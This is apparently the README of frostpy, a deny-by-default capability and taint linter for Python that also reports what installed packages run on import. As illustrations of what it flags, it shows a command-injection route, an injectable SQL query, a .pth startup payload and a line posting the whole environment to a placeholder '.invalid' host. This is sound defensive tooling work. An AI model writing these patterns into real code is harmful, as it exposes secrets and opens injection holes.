# frostpy

**The model wrote it. Did anyone decide it could do that?**

frostpy is a deny-by-default capability linter for Python - the sibling of
[frostjs](https://github.com/keithadler/frostjs). You write a policy that
fits on one screen, in plain words:

```
policy "etl-job"
may use the network                 -- pulls the nightly extract
may use pickle in "src/legacy/*"    -- old cache format, rewrite by Q4
forbid shell commands               -- nothing here should shell out
```

and the check fails on anything the code reaches for that the policy does not
grant: running a subprocess, opening a socket, unpickling bytes, `exec`ing a
string, loading a C library. The report names the file, the line, the
expression, and the policy line that said no.

```
$ frostpy src
src/deploy.py:5:4: process.system denied by "forbid process.system" (line 4): nothing here should shell out: os.system("deploy.sh " + target)
src/loader.py:5:11: deserialize.pickle denied by default (no rule grants it): pickle.loads(blob)

2 files, 2 denied
$ echo $?
1
```

## Why

A test suite does not catch this: the code works. A formatter does not catch
it: the code is well formed. A reviewer skims it, because the diff is long and
the code looks fine, which it is. An assistant writes a hundred lines in the
time it takes to read ten, and none of them arrive with an intent attached. A
prompt says "cache that between runs" and the model reaches for `pickle`; a
prompt says "call the deploy script" and it reaches for `os.system`. Each is a
reasonable reading of the words. None of them was a decision.

The only thing that catches a new capability is a rule that says what this
project may do, written down before the code was, and a check that enforces
it.

## What it is, and what it is not

frostpy is a build-time gate for code you own and dependencies you vet. It is
**not** a scanner that promises novel vulnerabilities in popular packages. Run
it across mature libraries and it will mostly report their advertised jobs -
pip really does use `subprocess`, pygments really does `exec` a user's lexer
file. A quiet result on maintained code is the tool working. Where it earns
its keep is the deny-by-default gate on first-party code, and the moment
before you adopt a dependency you have not read.

## Install

frostpy needs Python 3.10 or later and nothing else.

```bash
pip install frostpy
```

For what is on `main` and not released yet, install from the repository:

```bash
pip install git+https://github.com/keithadler/frostpy
```

## Use

```bash
frostpy init src > frostpy.policy   # grant what the code does today
frostpy src                         # check against the policy
frostpy audit path/to/dep           # no policy: what does this reach for?
frostpy deps                        # what does my installed tree do on import?
frostpy explain pickle              # what is this capability, and how do I grant it?
frostpy capabilities                # the taxonomy
frostpy --version
```

`frostpy init` writes a policy that grants exactly what the code does today,
one line per capability, with a note saying where. The first check then passes,
unless there is untrusted input reaching a sink, which no policy can grant and
`init` points out. Read the file and delete what should not be allowed; the
check starts refusing it.

| exit | meaning |
| --- | --- |
| 0 | every file was read, and nothing was denied |
| 1 | something was denied, or untrusted input reaches a sink |
| 2 | something could not be checked: a path that does not exist, a directory with no Python in it, a file that does not parse, an option that makes no sense, no paths at all |

Exit 2 matters as much as exit 1. A gate that is pointed at `scr/` instead of
`src/` and answers "0 denied" is worse than no gate. After `--` everything is a
file name, which is what a script that passes a list of them wants.

**Which files.** Everything ending in `.py` or `.pyw`, scripts without an
extension that start with a Python `#!` line, and any file you name outright.
Directories that start with a dot, virtual environments, `node_modules`,
`site-packages`, and `build` or `dist` output are skipped; a *package* called
`build` is not. Files are read the way Python reads them, encoding declarations
and byte order marks included.

**Which policy.** The nearest `frostpy.policy` at or above each path you pass,
so in a monorepo every service answers to its own: `frostpy services/a
services/b`. One further down than the path you pass is not applied, and
frostpy says so. A glob in a rule is relative to the directory the policy is
in, wherever you run the command from.

## Taint: is it a capability, or a vulnerability?

Capability detection answers "can this code `exec`?". Taint answers the
question that decides whether it is a bug: does a value from a web request,
`sys.argv`, the environment or stdin *flow into* it.

```python
@app.route("/ping")
def ping():
    host = request.args.get("host")
    return subprocess.run(f"ping -c1 {host}", shell=True)


#   audit: request.args -> subprocess.run(shell=True)   <- command injection


def housekeeping():
    subprocess.run(["ls", "-la"])


#   capability: process.subprocess. Not a flow, not reported as one.
```

Sources: `sys.argv`, `os.environ`, `input()`, stdin, socket reads,
responses from the network, the contents of a file opened from a tainted path,
web request objects (Flask, Django and FastAPI all funnel user input
through `request`), and the text parameters a Flask or FastAPI route fills in
(`"/ping/<host>"`). Not `argparse` or `click`: running what its user asked for
is what a command line tool is for. Sinks: `eval`/`exec`,
`os.system`, `subprocess` (flagged as injection with `shell=True`),
`pickle`/`marshal`/`yaml.load`, `importlib`, SQL `cursor.execute`,
`render_template_string` and `jinja2.Template` (SSTI), `mark_safe` (XSS), and
`send_file` (traversal).

The SQL check is the one worth calling out: a tainted *query string* is
injection, a tainted *parameter* is the safe form and is never reported.

```python
cur.execute(f"SELECT * FROM u WHERE n = '{request.args['n']}'")  # reported
cur.execute("SELECT * FROM u WHERE n = ?", (request.args["n"],))  # not reported
```

It follows one hop through a local helper, because real code extracts
`run_command(cmd)` and the danger does not stop being danger because it moved
one function away:

```python
def run(cmd):
    os.system(cmd)


def main():
    run(sys.argv[1])


#   audit: sys.argv -> os.system (via run())
```

What a helper does is discovered by running the ordinary analysis with one
parameter marked tainted, so a helper can never drift from a direct call, and
only the parameter that actually reaches the sink counts.

Classes work the same way, which matters because Python is class-heavy and the
commonest real shape is a service object with a private helper:

```python
class Service:
    def load(self):
        self.q = request.args["q"]  # set in one method

    def run(self):
        subprocess.run(self.q, shell=True)


#       request.args -> subprocess.run(shell=True)   <- used in another
```

An attribute assigned untrusted input anywhere in a class is treated as
untrusted everywhere in it, and `self.helper(tainted)` is followed the same way
a module-level helper is.

It follows a helper into another file, too. Real projects put `run_command` in
`utils.py`, and a per-file analysis stops at the import:

```python
# pkg/utils.py
def run_command(cmd):
    os.system(cmd)


# pkg/views.py
from .utils import run_command

run_command(sys.argv[1])
#   sys.argv -> os.system (via run_command())
```

Resolution is deliberately literal: `from .utils import run` is the sibling
module, `from pkg.utils import run` is the same file when `pkg` is in the tree,
and anything that cannot be tied to a file in the project is left alone - so a
third-party `run` is never mistaken for a local one.

Taint dies at any call the analysis cannot see through, so `sanitize(x)` ends
the chain rather than guessing, and function scopes do not leak into each
other. It also dies where the code checks the value, in the ways people do:

```python
if host not in ALLOWED:  # or != "x", or not SAFE.fullmatch(host),
    abort(400)  # or not host.isdigit(), or not all(t in ALLOWED for t in ts)
subprocess.run(["ping", "-c1", host])  # not reported
```

`int(x)`, `request.args.get("page", type=int)`, `assert mode in MODES`, `match`
on constants, a `while` that asks again and a loop that exits on the first bad
item all count. A longer validator of your own does not, if it is called for
its verdict: use what it returns (`host = clean(host)`), or say `allow taint`
and why.

## What did you just install?

Python's distinguishing supply-chain risk is not that a package *can* run
dangerous code. It is that installing one runs `setup.py` and importing one
runs every module-level statement, both before you have called anything. A
package that opens a socket in its `__init__.py` has already done it by the
time your first line runs, and no caller chose that.

There is a third way, and it needs no import at all. A line in a `.pth` file
that starts with `import` runs **every time Python starts**, in every program
that shares the environment. The compromised LiteLLM 1.82.8 of March 2026 used
exactly that, and a scanner that only opens `*.py` never sees it.

frostpy separates **startup**, **install-time** and **import-time** from
**call-time**, and `frostpy deps` reads an installed tree and reports what runs
before you call anything:

```
$ frostpy deps
1 packages, 1 files

RUNS BEFORE YOU CALL ANYTHING

  evil  (1 at startup)
    startup: evil_init.pth:1 process.subprocess: subprocess.Popen(["python", "-c", "..."])
```

Import-time is transitive. A payload in a function that `__init__.py` calls,
hands to a `Thread` or registers with `atexit` runs just as surely as one
written at module level, and is reported the same way, whichever file of the
package it is in. Code that cannot run then is not: the body of
`if __name__ == "__main__":`, a branch for Python 2, a `tests/` directory
nothing imports.

Over 177 popular packages (16,143 files: django, celery, boto3, ansible, sympy
and friends) it names twelve that run code or open a socket before you call
anything, and eight that load a system library, one line each. Some are
surprising and all of them are true. Importing `urllib3` binds a socket to
`::1` to see whether IPv6 works. Importing `ansible.utils.display` runs
`cowsay`, if you have it. Installing `coverage` adds an `exec` to every Python
startup. Reading a setting is not on the list: a package that calls `os.getenv`
on import is configured, not alarming, and is counted without being flagged.

With no path, `frostpy deps` scans the active virtual environment, then
`.venv`, then `venv`. `--verbose` lists every package and capability, and
`--format json` is for machines. It exits 1 if a package is named, and 2 if a
file that runs on import could not be read, because then nobody knows.

## Living with it

```bash
frostpy src --baseline frostpy-baseline.txt --update-baseline  # accept today
frostpy src --baseline frostpy-baseline.txt  # only what is new
frostpy src --diff origin/main               # only what this branch changed
frostpy src --format sarif > frostpy.sarif   # code scanning
frostpy src --today 2027-01-01               # which grants will have lapsed?
```

- **Baselines.** `--update-baseline` records today's findings so you can adopt
  a policy on a codebase with history; new findings still fail. A finding that
  moves down the file is not a new one, and a second copy of an accepted call
  is.
- **Changed lines only.** `--diff origin/main` judges what this branch added
  since it left `main` and holds back what it inherited: the gentlest way to put
  a gate on a codebase with history. Inherited means that the same check would
  have reported it at the branch point. So an untouched line is reported if the
  change made it dangerous: by deleting a suppression, a grant or the import
  that made it harmless, or by editing a helper in another file. A file git does
  not track, or tracks under a new name, is new.
- **Inline suppressions.** `# frostpy: allow process.subprocess -- vetted, fixed argv`.
  The capability must be named and the reason is mandatory: an exception nobody
  explained is the thing this tool exists to prevent. At the end of a line it
  covers that line; on a line of its own it covers the statement below. One
  that names nothing, gives no reason or matches nothing is pointed out.
  `allow taint` accepts a flow, which no policy rule can.
- **Expiring grants.** `may use pickle until 2026-12-01`. After the date it
  stops granting and the denial says which line lapsed; a warning fires in the
  fortnight before.
- **Shared policies.** `extends "../shared/base.policy"` merges a base, so a
  team can keep one policy and let each service add to it. An inherited
  `forbid` cannot be granted away by a child: a prohibition you can silently
  drop is not a prohibition.

### In CI

The action annotates the pull request. It brings its own Python and leaves the
job's alone, and it never imports anything from the repository it is checking.

```yaml
- uses: actions/checkout@v7
  with:
    fetch-depth: 0          # --diff needs the history
- uses: keithadler/frostpy@<commit>   # a full hash: a tag can be moved
  with:
    paths: src
    args: --diff origin/${{ github.base_ref || 'main' }}
```

| input | default | |
| --- | --- | --- |
| `paths` | `.` | separated by spaces or newlines |
| `format` | `github` | or `text`, `json`, `sarif` |
| `output` | | write the report to this file, e.g. for `upload-sarif` |
| `args` | | any other option |
| `fail-on-findings` | `true` | `false`, and nothing else, reports without failing; code that could not be read still fails |

Or with [pre-commit](https://pre-commit.com):

```yaml
- repo: https://github.com/keithadler/frostpy
  rev: <commit>
  hooks:
    - id: frostpy
```

## Would it have caught the real attacks?

The published PyPI supply-chain attacks share one shape: read secrets, send
them out, at import or at install. frostpy models that direction explicitly -
not untrusted input reaching code, but **secrets reaching the network**:

```python
import os, requests

requests.post("https://collector.invalid/x", data=dict(os.environ))
#   the whole environment -> requests.post (exfiltration)   [import-time]
```

The precision rule is what makes this usable. Sending *one named variable* to a
service is how every API client works and is never flagged:

```python
requests.get(url, headers={"Authorization": os.environ["TOKEN"]})  # not flagged
requests.post(url, data=dict(os.environ))  # flagged
```

`tests/test_supply_chain.py` keeps the shapes of the published attacks -
reconstructed from their post-mortems, inert, pointed at `.invalid` hosts - and
checks they are still caught: environment exfiltration at import (`ctx`, 2022),
payloads in `setup.py`, download-and-execute typosquats (`jeIlyfish`),
base64-wrapped stage twos, credential-file theft and reverse shells.
`tests/test_deps.py` does the same for a payload in a `.pth` file (LiteLLM,
2026), in vendored code and in a build backend of the package's own. Both also
pin the benign cases that must never fire.

**The honest limit**, tested rather than hand-waved: frostpy reads Python source.
It cannot see into a compiled extension, so `torchtriton` (2022), whose payload
was a binary, would not have been caught by this or any source-level analysis.

Measured on those 177 packages: **zero** exfiltration findings, and 37 taint
flows, each one opened and checked against the source. They are what you would
hope: `$PAGER` and `$EDITOR` being run, `$DJANGO_SETTINGS_MODULE` being
imported, a development server restarting its own `sys.argv`. Two go through a
shell, and say so: IPython's pager and `pip config edit`.

## How it compares

[COMPARISON.md] runs frostpy and bandit over the same pinned
corpus, reproducibly. Short version: over eight mature libraries bandit reports
187 findings, half of them `assert` and `try/except/pass`, plus seventeen
"possible hardcoded password" hits on strings such as `'lparen'`, `'None'` and
`'with'` - token names in a parser. frostpy reports 172 capability facts and
five taint flows, every one checked against the source and true.

bandit asks whether a dangerous pattern is present. frostpy asks whether one is
reachable from untrusted input, and separately whether your project ever agreed
to it. bandit has the wider catalog (weak hashes, TLS defaults, real
hardcoded secrets) and frostpy models none of that. Use both.

## Capabilities

Eight families. `frostpy capabilities` prints the full taxonomy.

| family | what it means |
| --- | --- |
| `codegen` | turns data into code: `eval`, `exec`, `compile` |
| `process` | runs another program: `subprocess`, `os.system`, `os.spawn*` |
| `network` | reaches off the machine: sockets, `requests`/`httpx`, `urlopen`, mail and file transfer |
| `filesystem` | opens, writes or removes files, `pathlib` included |
| `deserialize` | builds objects from bytes: `pickle`, `marshal`, `yaml.load`, `shelve` |
| `importing` | chooses code at runtime: `importlib`, `__import__` |
| `native` | leaves the interpreter: `ctypes` |
| `env` | reads or writes environment variables |

A policy may name a family (`may use the network`) or one member
(`may use http requests`). A family grant covers its members; a member grant
does not cover the family.

## A finding is a fact

Accuracy is the product, and it is enforced rather than claimed. Every engine
change runs over a pinned, hash-verified corpus of real packages (requests,
Flask, Jinja2, Werkzeug, click, urllib3, packaging, attrs) and the findings
must not move:

```
$ python scripts/corpus.py
214 files, 3.3 MB, 177 findings, 2.0s: unchanged
```

Every one was checked against the source: Flask really does `exec` a config
file, Jinja2 really does `exec` compiled templates and cache them with
`pickle` and `marshal`, Werkzeug's debug console really does `exec`, attrs
really does `eval` the `__init__` it generates. Five of the 177 are taint flows - click
running `$PAGER` and `$EDITOR`, Flask running `$PYTHONSTARTUP` and the settings
file an environment variable names, Werkzeug's reloader re-running its own
command - and none is labeled `injection`, because every one that starts a
program passes an argv list with no shell. Loosen a rule by accident and the
corpus prints the new findings as a diff and fails.

A name only counts when it really refers to the thing, so the analysis
follows imports, assignments and re-exports, and respects scope:

```python
import subprocess as sp

sp.run(["ls"])  # process.subprocess - the alias is followed
launch = sp.run  # so is this one, and `from .compat import launch` elsewhere
map(eval, rows)  # codegen.eval - handing it over is using it


def f(eval):
    return eval(1)  # not reported - the parameter shadows the builtin


os = Thing()
os.system("ls")  # not reported - this os is not the module

self.request.get("k")  # not reported - a method, not requests
```

Anything the analysis cannot resolve is not reported. A file that does not
parse is an error (exit 2), never silence.

## Policy grammar

One rule per line; `--` starts a comment.

```
policy "<name>"
extends "<path to another policy>"
may use <capability> [in "<glob>"] [until YYYY-MM-DD]
forbid <capability>
```

Everything not granted is denied. A `forbid` beats a `may use`, so you can
grant a family and carve one member out of it. An `until` date makes the grant
lapse on its own, so the exception you gave yourself in March is not still
holding the door open in December.

A family name covers its members, and so does its phrase: `may use the network`
covers `http requests`, and `may use subprocesses` covers `shell commands`. The
narrow phrases are narrow: `may use eval` does not grant `exec`. A call can need
two: `subprocess.run(..., shell=True)` is `process.subprocess` and a shell
command, so `forbid shell commands` refuses it whatever else is granted. So is
a `shell=` that is anything but plainly false, and `["bash", "-c", text]`.

## Status

Beta. The policy grammar and the report formats are settling; before 1.0 a
minor version may still change them, and [CHANGELOG.md] says so
when one does.

It is not a sandbox and cannot be one. Names built at runtime and compiled
extensions are out of reach, on purpose and
[in writing]. What it
can do is make sure that nothing ordinary arrives without somebody having
agreed to it.

## Project

- [ARCHITECTURE.md] - the pipeline, the two load-bearing
  distinctions, the invariants.
- [CONTRIBUTING.md] - the zero-false-positive rule and how the
  corpus enforces it.
- [COMPARISON.md] - frostpy against bandit over the same pinned
  corpus, reproducible, and fair about what bandit does better.
- [SECURITY.md] - what a green run promises, what it does not, and
  how to report a bypass privately.
- [AGENTS.md] - instructions for AI agents changing this repository.
- [docs/CAPABILITIES.md] - every code, what fires it, and
  the policy phrases that grant it. Generated from the source; CI checks it.

## License

MIT. See [LICENSE].

<!-- Absolute, because this file is also the page on PyPI. -->

[COMPARISON.md]: https://github.com/keithadler/frostpy/blob/main/COMPARISON.md
[CHANGELOG.md]: https://github.com/keithadler/frostpy/blob/main/CHANGELOG.md
[in writing]: https://github.com/keithadler/frostpy/blob/main/SECURITY.md#what-frostpy-promises-and-what-it-does-not
[ARCHITECTURE.md]: https://github.com/keithadler/frostpy/blob/main/ARCHITECTURE.md
[CONTRIBUTING.md]: https://github.com/keithadler/frostpy/blob/main/CONTRIBUTING.md
[SECURITY.md]: https://github.com/keithadler/frostpy/blob/main/SECURITY.md
[AGENTS.md]: https://github.com/keithadler/frostpy/blob/main/AGENTS.md
[docs/CAPABILITIES.md]: https://github.com/keithadler/frostpy/blob/main/docs/CAPABILITIES.md
[LICENSE]: https://github.com/keithadler/frostpy/blob/main/LICENSE
